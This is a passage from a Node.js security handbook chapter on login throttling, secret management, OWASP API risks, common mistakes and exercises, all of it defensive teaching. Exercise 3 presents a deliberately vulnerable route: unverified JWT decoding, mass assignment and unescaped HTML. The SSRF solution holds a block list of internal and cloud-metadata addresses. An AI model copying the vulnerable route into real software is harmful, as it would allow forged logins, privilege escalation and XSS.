│ Credential  │ Leaked email/password    │ Per-IP limits, bot        │
│ stuffing    │ pairs from other sites   │ detection, MFA            │
├─────────────┼──────────────────────────┼───────────────────────────┤
│ Distributed │ Many IPs against one     │ Per-account limit (IP     │
│ guessing    │ account                  │ limits do not help)       │
└─────────────┴──────────────────────────┴───────────────────────────┘
```

### Code example: per-account throttle

```js
// file: src/middleware/login-throttle.js
import { AppError } from '#lib/errors';

// Limits failed logins per account (an attacker can rotate IP addresses, but not the target account).
// After `maxFailures`, the account waits, and each further failure doubles the wait.
// In memory for the example; use Redis with several instances (chapter 8).
export function createLoginThrottle({ maxFailures = 5, baseLockMs = 60_000, maxLockMs = 15 * 60_000, now = Date.now } = {}) {
  const failures = new Map();           // key -> { count, lockedUntil }

  return {
    check(key) {
      const entry = failures.get(key);
      if (entry && entry.lockedUntil > now()) {
        const seconds = Math.ceil((entry.lockedUntil - now()) / 1000);
        throw new AppError(429, 'TOO_MANY_ATTEMPTS', 'Too many failed attempts, try again later',
          { headers: { 'Retry-After': String(seconds) } });
      }
    },
    fail(key) {
      const entry = failures.get(key) ?? { count: 0, lockedUntil: 0 };
      entry.count++;
      if (entry.count >= maxFailures) {
        entry.lockedUntil = now() + Math.min(baseLockMs * 2 ** (entry.count - maxFailures), maxLockMs);
      }
      failures.set(key, entry);
      if (failures.size > 100_000) failures.delete(failures.keys().next().value);   // bounded memory
    },
    succeed(key) { failures.delete(key); },
  };
}
```

From the tests: after 5 wrong passwords, the **correct** password gets `429` with `Retry-After`. The next lock lasts 2 minutes, then 4,
up to 15. A successful login resets the counter.

```text
┌─────────────────────┬────────────┬─────────────────────────────────┐
│ Layer               │ Key        │ Limit here                      │
╞═════════════════════╪════════════╪═════════════════════════════════╡
│ Edge (CDN, gateway) │ IP         │ Coarse, cheap                   │
├─────────────────────┼────────────┼─────────────────────────────────┤
│ All /auth routes    │ IP         │ 20 per minute                   │
├─────────────────────┼────────────┼─────────────────────────────────┤
│ Login               │ Account    │ 5 failures, then 1, 2, 4...     │
│                     │ (email)    │ minutes                         │
└─────────────────────┴────────────┴─────────────────────────────────┘
```

Trade-offs:

- **Lockout can be abused** to lock a victim out. Temporary, growing delays are less disruptive than permanent locks; offer "unlock by
  email link".
- **Count failures per account and per IP** separately.
- **Store counters in Redis** with several instances (chapter 8).
- **Multi-factor authentication** (TOTP apps, passkeys) defeats credential stuffing far better than any limit. **Passkeys
  (WebAuthn)** remove passwords altogether, and are worth considering for new consumer apps.
- Check new passwords against known breaches (the Have I Been Pwned range API sends only the first 5 characters of a hash).

---

## 6.15 Secure environment variable management

### Introduction

**Secrets** are values that grant access: database passwords, signing keys, API keys. Configuration management decides where they are
stored, how the app receives them, and who can see them.

### Why it matters

Leaked secrets are one of the most common causes of breaches, and the most common leaks are boring: a committed `.env` file, a log
line, an error message, a screenshot.

### Where secrets come from

```text
┌─────────────┬──────────────────────────────────────────────────────┐
│ Environment │ Source                                               │
╞═════════════╪══════════════════════════════════════════════════════╡
│ Local       │ .env file (gitignored); .env.example committed with  │
│ development │ names only                                           │
├─────────────┼──────────────────────────────────────────────────────┤
│ CI          │ The CI system's secret storage                       │
├─────────────┼──────────────────────────────────────────────────────┤
│ Production  │ Secret manager (AWS Secrets Manager, GCP Secret      │
│             │ Manager, Vault), injected as env vars or files       │
├─────────────┼──────────────────────────────────────────────────────┤
│ Kubernetes  │ Secrets, ideally synced from a secret manager;       │
│             │ mounted as files                                     │
└─────────────┴──────────────────────────────────────────────────────┘
```

### Code example: validate, never print

```js
// file: src/config.js
import { z } from 'zod';

const wholeNumber = () => z.string().trim().regex(/^\d+$/).transform(Number);

const schema = z.object({
  NODE_ENV: z.enum(['development', 'test', 'production']).default('development'),
  PORT: wholeNumber().default(3000),
  TRUST_PROXY: wholeNumber().default(0),
  // A secret is required, and must be long enough to resist guessing.
  ACCESS_TOKEN_SECRET: z.string().min(43, 'must be at least 32 bytes (43 base64url characters)'),
  CORS_ORIGINS: z.string().default('')
    .transform((s) => s.split(',').map((o) => o.trim()).filter(Boolean))
    .pipe(z.array(z.url())),
});

export function loadConfig(env = process.env) {
  const result = schema.safeParse(env);
  if (!result.success) {
    // Name the variables that are wrong, but never print their values.
    const problems = result.error.issues.map((i) => `${i.path.join('.')}: ${i.message}`);
    throw new Error(`Invalid configuration:\n  ${problems.join('\n  ')}`);
  }
  const config = result.data;
  return Object.freeze({
    ...config,
    accessTokenKey: new TextEncoder().encode(config.ACCESS_TOKEN_SECRET),
    secureCookies: config.NODE_ENV === 'production',
    // Hide secrets when the config object is logged or inspected.
    toJSON: () => ({ ...config, ACCESS_TOKEN_SECRET: '[redacted]' }),
    [Symbol.for('nodejs.util.inspect.custom')]: () => ({ ...config, ACCESS_TOKEN_SECRET: '[redacted]' }),
  });
}
```

```text
$ ACCESS_TOKEN_SECRET=short CORS_ORIGINS=nope node src/server.js
Invalid configuration:
  ACCESS_TOKEN_SECRET: must be at least 32 bytes (43 base64url characters)
  CORS_ORIGINS.0: Invalid URL
```

The error names the variable and the problem, **never the value**. `toJSON` and `inspect.custom` redact the secret wherever the
config object is logged.

### Where secrets leak

```js
// file: demos/secrets.mjs
import { execFileSync } from 'node:child_process';
import { inspect } from 'node:util';
import { loadConfig } from '../src/config.js';

process.env.ACCESS_TOKEN_SECRET = 'q'.repeat(43);
const config = loadConfig();
console.log('logged config  :', inspect(config).includes('qqqq') ? 'LEAKS THE SECRET' : 'secret redacted');
console.log('JSON of config :', JSON.stringify(config).includes('qqqq') ? 'LEAKS THE SECRET' : 'secret redacted');

// Child processes inherit the whole environment by default.
const child = (env) => execFileSync(process.execPath, ['-e', 'console.log(process.env.ACCESS_TOKEN_SECRET ? "child sees the secret" : "child does not")'],
  { env, encoding: 'utf8' }).trim();
console.log('default env    :', child(undefined));
console.log('minimal env    :', child({ PATH: process.env.PATH }));

// Secrets in URLs end up in logs and error messages.
try { await fetch('http://user:p4ssw0rd@localhost:1/?api_key=sk_live_123'); }
catch (e) { console.log('fetch error    :', e.message.includes('sk_live') || e.cause?.message?.includes('sk_live') ? 'contains the key' : 'no key in message'); }
try { new URL('http://user:p4ssw0rd@localhost/?api_key=sk_live_123').searchParams.get('x').trim(); }
catch { console.log('URL.href       :', new URL('http://user:p4ssw0rd@localhost/?api_key=sk_live_123').href); }
```

```text
$ node demos/secrets.mjs
logged config  : secret redacted
JSON of config : secret redacted
default env    : child sees the secret
minimal env    : child does not
fetch error    : contains the key
URL.href       : http://user:p4ssw0rd@localhost/?api_key=sk_live_123
```

- **Child processes inherit the environment.** A command you run with `execFile` (ffmpeg, a script from a package) gets every secret.
  Pass a minimal `env`.
- **Secrets in URLs end up in error messages** and logs. Send API keys in headers. Never log full URLs of outgoing requests without
  removing credentials.
- **Error tracking tools** capture request bodies and environment variables; configure their scrubbing.
- **`process.env` is readable by every dependency.** That is a reason to keep dependencies few and reviewed.

### Practices

1. **Never commit secrets.** Scan for them in CI (gitleaks, GitHub secret scanning) and in pre-commit hooks.
2. **If one leaks, rotate it.** Deleting the commit is not enough: history, forks and caches keep it.
3. **Different secrets per environment.** A leaked staging key must not open production.
4. **Least privilege:** a database user for the app that cannot drop tables; API keys with minimal scopes.
5. **Plan rotation:** support two valid keys during a change. JWT keys get a `kid` header so that old and new can coexist.
6. **Prefer short-lived credentials** (cloud IAM roles, workload identity) over long-lived keys.

---

## 6.16 API security best practices

The **OWASP API Security Top 10** (2023) is the standard list of API risks. Where each is handled in this handbook:

```text
┌─────────────────────┬───────────────┬───────────────────┬──────────┐
│ Risk                │ Meaning       │ Defence           │ Section  │
╞═════════════════════╪═══════════════╪═══════════════════╪══════════╡
│ API1 Broken object  │ Reading       │ Ownership checks  │ 6.7      │
│ level authorization │ others'       │ in queries        │          │
│                     │ objects by id │                   │          │
├─────────────────────┼───────────────┼───────────────────┼──────────┤
│ API2 Broken         │ Weak login,   │ Hashing,          │ 6.2-6.5, │
│ authentication      │ tokens        │ throttling, token │ 6.14     │
│                     │               │ checks            │          │
├─────────────────────┼───────────────┼───────────────────┼──────────┤
│ API3 Broken object  │ Mass          │ Strict schemas,   │ 5.9, 6.7 │
│ property level      │ assignment,   │ response shaping  │          │
│ authorization       │ over-exposure │                   │          │
├─────────────────────┼───────────────┼───────────────────┼──────────┤
│ API4 Unrestricted   │ No limits     │ Rate limits,      │ 5.10,    │
│ resource            │               │ sizes, page       │ 5.13     │
│ consumption         │               │ limits, timeouts  │          │
├─────────────────────┼───────────────┼───────────────────┼──────────┤
│ API5 Broken         │ Customer      │ Role checks on    │ 6.7      │
│ function level      │ calls admin   │ every route       │          │
│ authorization       │ function      │                   │          │
├─────────────────────┼───────────────┼───────────────────┼──────────┤
│ API6 Unrestricted   │ Bots buying   │ Per-user limits,  │ 6.14     │
│ access to sensitive │ all stock     │ bot detection     │          │
│ flows               │               │                   │          │
├─────────────────────┼───────────────┼───────────────────┼──────────┤
│ API7 Server side    │ Server        │ Allow-list hosts, │ Exercise │
│ request forgery     │ fetches a     │ block internal    │ 5        │
│                     │ user-given    │ IPs               │          │
│                     │ URL           │                   │          │
├─────────────────────┼───────────────┼───────────────────┼──────────┤
│ API8 Security       │ Default       │ Headers, generic  │ 5.7,     │
│ misconfiguration    │ settings,     │ errors, CORS      │ 6.9,     │
│                     │ verbose       │ allow-list        │ 6.13     │
│                     │ errors        │                   │          │
├─────────────────────┼───────────────┼───────────────────┼──────────┤
│ API9 Improper       │ Forgotten old │ Version           │ 5.11     │
│ inventory           │ versions      │ retirement,       │          │
│ management          │               │ inventory         │          │
├─────────────────────┼───────────────┼───────────────────┼──────────┤
│ API10 Unsafe        │ Trusting      │ Validate, time    │ 4.4      │
│ consumption of APIs │ third-party   │ out, limit        │          │
│                     │ responses     │                   │          │
└─────────────────────┴───────────────┴───────────────────┴──────────┘
```

### Checklist for every endpoint

- [ ] Authenticated, unless public on purpose
- [ ] Authorized: role **and** ownership
- [ ] Every input validated with a strict schema
- [ ] Response contains only fields this caller may see
- [ ] Limits: body size, page size, rate, timeout
- [ ] Errors do not reveal internals
- [ ] Logged with the user id and request id, without secrets or full personal data
- [ ] Tested with another user's ids, without a token, and with the wrong role

### Dependencies and runtime

- Run `npm audit` in CI and update regularly; read [section 1.9](01-NodeJS-Fundamentals.md#19-npm-npx-and-packagejson) on lock files
  and install scripts.
- Run Node as a **non-root user** in containers ([section 12.3](12-Production-and-Deployment.md#123-docker-fundamentals-for-nodejs)).
- Keep Node on a supported **LTS** with security releases applied.
- Use HTTPS everywhere, including between services where possible.

---

## Best practices

1. **Authenticate, then authorize, on every route.** Default to deny.
2. **Argon2id** (or scrypt) for passwords; rehash old hashes at login; limit password length.
3. **Same answer and same time** for unknown users and wrong passwords.
4. **Short access tokens; rotating, hashed, revocable refresh tokens** with reuse detection.
5. **Pin JWT algorithms, issuer and audience.** Never put secrets in the payload.
6. **Cookies: HttpOnly, Secure, SameSite**, narrow Path; regenerate session ids at login.
7. **Scope queries to the user**; return 404 for others' objects.
8. **OIDC:** use a library; check state, PKCE, nonce, audience; identify users by issuer and subject.
9. **CORS allow-list**; never reflect arbitrary origins with credentials.
10. **CSRF protection** for every cookie-authenticated, state-changing route.
11. **Parameters for values, allow-lists for identifiers**, schemas against NoSQL operators.
12. **Check the headers really sent**; strict CSP for APIs.
13. **Per-account and per-IP** login limits; offer MFA or passkeys.
14. **Validate configuration, redact secrets**, minimal environments for child processes.

---

## Common mistakes

```text
┌────────────────────────────┬────────────────────┬──────────────────┐
│ Mistake                    │ Result             │ Fix              │
╞════════════════════════════╪════════════════════╪══════════════════╡
│ Checking login but not     │ IDOR: users read   │ Scope queries by │
│ ownership                  │ others' data       │ user             │
├────────────────────────────┼────────────────────┼──────────────────┤
│ 403 for others' objects    │ Confirms they      │ 404              │
│                            │ exist              │                  │
├────────────────────────────┼────────────────────┼──────────────────┤
│ SHA-256 or MD5 for         │ Fast cracking      │ Argon2id         │
│ passwords                  │                    │                  │
├────────────────────────────┼────────────────────┼──────────────────┤
│ bcrypt with very long      │ Only 72 bytes      │ Argon2id, or     │
│ inputs                     │ count              │ limit length     │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Different errors for       │ Account            │ One message,     │
│ unknown user               │ enumeration        │ dummy hash       │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Accepting the token's alg  │ alg none, key      │ algorithms       │
│                            │ confusion          │ option           │
├────────────────────────────┼────────────────────┼──────────────────┤
│ No aud or iss check        │ Tokens from other  │ Verify both      │
│                            │ services accepted  │                  │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Personal data in JWT       │ Readable by anyone │ Keep payload     │
│ payload                    │                    │ minimal          │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Long-lived JWTs without    │ Cannot revoke      │ 15 min + refresh │
│ refresh                    │                    │ tokens           │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Refresh tokens stored in   │ Leaked table =     │ Store hashes     │
│ plain text                 │ logins             │                  │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Find-then-update for token │ Two refreshes      │ Atomic mark-used │
│ use                        │ succeed            │                  │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Tokens in localStorage     │ Stolen by XSS      │ Memory +         │
│                            │                    │ HttpOnly cookie  │
├────────────────────────────┼────────────────────┼──────────────────┤
│ No session regenerate at   │ Session fixation   │ regenerate()     │
│ login                      │                    │                  │
├────────────────────────────┼────────────────────┼──────────────────┤
│ MemoryStore in production  │ Leak, lost         │ Redis store      │
│                            │ sessions           │                  │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Origin reflected with      │ Any site reads     │ Allow-list       │
│ credentials                │ user data          │                  │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Believing CORS protects    │ Unprotected        │ Authenticate     │
│ the server                 │ endpoints          │ everything       │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Cookie auth without CSRF   │ Forged actions     │ SameSite +       │
│ checks                     │                    │ Origin check     │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Raw HTML from users        │ Stored XSS         │ Escape,          │
│                            │                    │ sanitize, CSP    │
├────────────────────────────┼────────────────────┼──────────────────┤
│ String-built SQL           │ Full database      │ Parameters       │
│                            │ access             │                  │
├────────────────────────────┼────────────────────┼──────────────────┤
│ req.body as a Mongo filter │ $ne login bypass   │ Validate types   │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Trusting Helmet's CSP      │ Weaker policy than │ useDefaults:     │
│ defaults blindly           │ intended           │ false, test it   │
├────────────────────────────┼────────────────────┼──────────────────┤
│ IP-only login limits       │ Distributed        │ Per-account      │
│                            │ attacks pass       │ throttle         │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Secret values in error     │ Leaks in logs      │ Name, never      │
│ messages                   │                    │ value            │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Secrets inherited by child │ Leaks to tools     │ Minimal env      │
│ processes                  │                    │                  │
├────────────────────────────┼────────────────────┼──────────────────┤
│ Linking OIDC accounts by   │ Account takeover   │ iss + sub        │
│ email                      │                    │                  │
└────────────────────────────┴────────────────────┴──────────────────┘
```

---

## Key takeaways

- **Authentication** = who; **authorization** = what. Most real breaches are authorization failures.
- **Argon2id** with stored parameters; constant-time comparison; same response and timing for every failure.
- **Sessions** are simple and revocable; **JWTs** are verifiable anywhere but not revocable. Combine short JWTs with **rotating refresh
  tokens** when you need them.
- **Reuse detection** turns a stolen refresh token into a forced logout.
- **OIDC** adds an ID token to OAuth 2.0. `state`, PKCE and `nonce` each stop a different attack; identify users by `iss` + `sub`.
- **CORS** controls which pages may read responses. It is not access control.
- **CSRF** needs cookies; **XSS** needs unescaped output; **injection** needs input mixed into commands.
- **Check what you actually send**: tests found Helmet merging a weaker CSP and missing checks in this chapter's own code.
- **Secrets** are validated, redacted, rotated, and kept out of URLs, logs and child processes.

---

## Practical exercises

**1. Classify.** For each, say whether it is authentication or authorization, and the status code: (a) expired access token (b) a
customer calls `POST /orders/1/refund` (c) a customer reads another customer's invoice (d) wrong password (e) a valid token from
another service's issuer.

<details>
<summary>Solution</summary>

(a) Authentication, 401. (b) Authorization by role, 403. (c) Authorization by ownership, 404. (d) Authentication, 401. (e)
Authentication: the token is not valid **for this API**, 401.

</details>

**2. Change password.** Design `POST /auth/change-password`. What must it check, and what must happen to existing sessions and refresh
tokens? Write the tests first.

<details>
<summary>Solution</summary>

Require authentication **and** the current password (a stolen access token alone must not be enough). Validate the new password
(length, not breached, not equal to the old one). Hash it, then `logoutEverywhere(userId)`: every refresh token is revoked, so other
devices are logged out within 15 minutes. Issue new tokens for the current device. Notify the user by email. Tests: wrong current
password (401, and counts toward the throttle), success, old refresh tokens rejected afterwards, a short new password (422).

</details>

**3. Find the vulnerabilities.**

```js
app.post('/api/profile', async (req, res) => {
  const token = req.headers.authorization.split(' ')[1];
  const user = jwt.decode(token);
  await db.collection('users').updateOne({ _id: user.id }, { $set: req.body });
  res.send(`<h1>Saved, ${req.body.name}</h1>`);
});
```

<details>
<summary>Solution</summary>

1. `jwt.decode` does **not verify** the signature: anyone can forge a token for any user. Use `verify` with pinned algorithms, issuer
   and audience.
2. A missing header crashes on `.split` (500 instead of 401).
3. `$set: req.body` is mass assignment: the user can set `role: 'admin'` or `email_verified: true`. Validate with a strict schema of
   allowed fields.
4. `req.body.name` in HTML without escaping: XSS.
5. No CSRF consideration if the API ever accepts cookies. And an API should return JSON, not HTML.

</details>

**4. Server-side sessions with Redis.** After reading chapter 8, change `demos/sessions.mjs` to use `connect-redis`, and run two
instances behind one port. Show that a login on one is valid on the other, and that logout on one ends it on both.

**5. SSRF.** A feature lets users import a product image from a URL: the server downloads it. Which URLs must be refused, and how?

<details>
<summary>Solution</summary>

Refuse anything that is not `https:`, and any host that **resolves** to a private, loopback, link-local or cloud-metadata address
(`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `127.0.0.0/8`, `169.254.169.254`, `::1`, `fc00::/7`). Resolve DNS yourself and
connect to the checked address (an attacker's DNS can return a public address first and a private one later). Do not follow redirects
without checking each one. Limit size and time, and check the content with magic bytes
([section 4.7](04-Core-Modules.md#47-buffer-working-with-binary-data)). Simplest: an allow-list of image hosts.

</details>

**6. Measure the cost.** With `crypto.argon2`, find the `memory` and `passes` values that take about 100 ms on your laptop and on your
production CPU. How many logins per second can 4 thread-pool threads handle at that cost, and what does that imply for the login rate
limit?

<details>
<summary>Solution</summary>

About 4 threads ÷ 0.1 s = 40 hashes per second per instance, shared with all other thread-pool work (file reads, DNS). A burst above
that queues, and starves the pool ([section 1.5](01-NodeJS-Fundamentals.md#15-libuv-and-its-role)). Set the per-IP and global login
limits below that capacity, or move hashing to a worker pool or a dedicated auth service.

</details>

---

## Related files

- Previous: [05-Express-and-API-Development.md](05-Express-and-API-Development.md)
- [00-README.md](00-README.md): roadmap
- [examples/06-security/](examples/06-security/): the API, tests and attack demos; `sh run-all.sh`
- Next: [07-Database-Integration.md](07-Database-Integration.md): MongoDB, Mongoose, PostgreSQL, pools, transactions, migrations, Prisma
- [PostgreSQL: backup, security and monitoring](../postgreSQL/16-Backup-Security-and-Monitoring.md)

## Sources

- [OWASP API Security Top 10 (2023)](https://owasp.org/API-Security/editions/2023/en/0x11-t10/)
- [OWASP Cheat Sheets](https://cheatsheetseries.owasp.org/): Password Storage, Authentication, Session Management, CSRF, XSS, JWT
- [RFC 9700: OAuth 2.0 Security Best Current Practice](https://www.rfc-editor.org/rfc/rfc9700)
- [RFC 7636: PKCE](https://www.rfc-editor.org/rfc/rfc7636) and [OpenID Connect Core 1.0](https://openid.net/specs/openid-connect-core-1_0.html)
- [jose](https://github.com/panva/jose), [Helmet](https://helmetjs.github.io/), [express-session](https://github.com/expressjs/session)
- [MDN: CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS) and [Fetch Metadata](https://developer.mozilla.org/en-US/docs/Glossary/Fetch_metadata_request_header)
- [Node.js 26: crypto.argon2](https://nodejs.org/docs/latest-v26.x/api/crypto.html)
